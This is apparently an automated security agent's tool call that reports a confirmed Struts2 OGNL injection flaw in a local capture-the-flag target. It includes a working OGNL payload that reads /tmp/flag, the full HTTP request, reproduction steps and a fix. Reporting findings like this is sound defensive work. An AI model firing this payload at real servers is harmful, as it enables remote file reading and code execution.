# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上报已确认的 Struts2 OGNL 注入 RCE 风险","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"响应片段: \u003ch2\u003eYour message:\u003c/h2\u003e\u003cp\u003eflag{18bda514-8e51-45b5-86d6-e1cdf84ab406}\u003c/p\u003e；源码: SendMessageAction.setMessage() 中 ReflectionContextState.setDenyMethodExecution(ctx,false) + TextParseUtil.translateVariables(message, valueStack)。","parameter":"message","payload":"%{(new java.io.BufferedReader(new java.io.FileReader('/tmp/flag'))).readLine()}","reproduction":"1) POST http://127.0.0.1:32944/sendMessageAction.action，Content-Type: application/x-www-form-urlencoded；2) message=%{(new java.io.BufferedReader(new java.io.FileReader('/tmp/flag'))).readLine()}；3) 响应 HTTP 200，success.jsp 的 \u003cp\u003e 节点回显 flag{18bda514-8e51-45b5-86d6-e1cdf84ab406}。","request":"POST /sendMessageAction.action HTTP/1.1\r\nHost: 127.0.0.1:32944\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 100\r\n\r\nmessage=%25%7B(new%20java.io.BufferedReader(new%20java.io.FileReader('/tmp/flag'))).readLine()%7D","severity":"critical","solution":"移除对用户输入的 translateVariables/OGNL 求值；如需表达式功能改用白名单；升级 Struts2 并保持 excludedClasses/excludedPackageNames 默认限制，禁止 allowStaticMethodAccess。","summary":"目标 Struts 2.5.16 应用的 /sendMessageAction.action 将未经校验的 message 参数交给 TextParseUtil.translateVariables() 解析 %{...} OGNL 表达式，且 setMessage() 主动关闭 denyMethodExecution，struts.xml 又启用 allowStaticMethodAccess 并清空 excludedClasses/excludedPackageNames。未认证攻击者可在服务端执行任意 OGNL 表达式，读取任意文件与执行系统命令，已借此读取容器内 /tmp/flag。","target":"http://127.0.0.1:32944","title":"Struts2 OGNL 表达式注入导致远程代码执行 / Struts2 OGNL Injection RCE","type":"rce"},"identifier":"report_ognl_rce"}
```

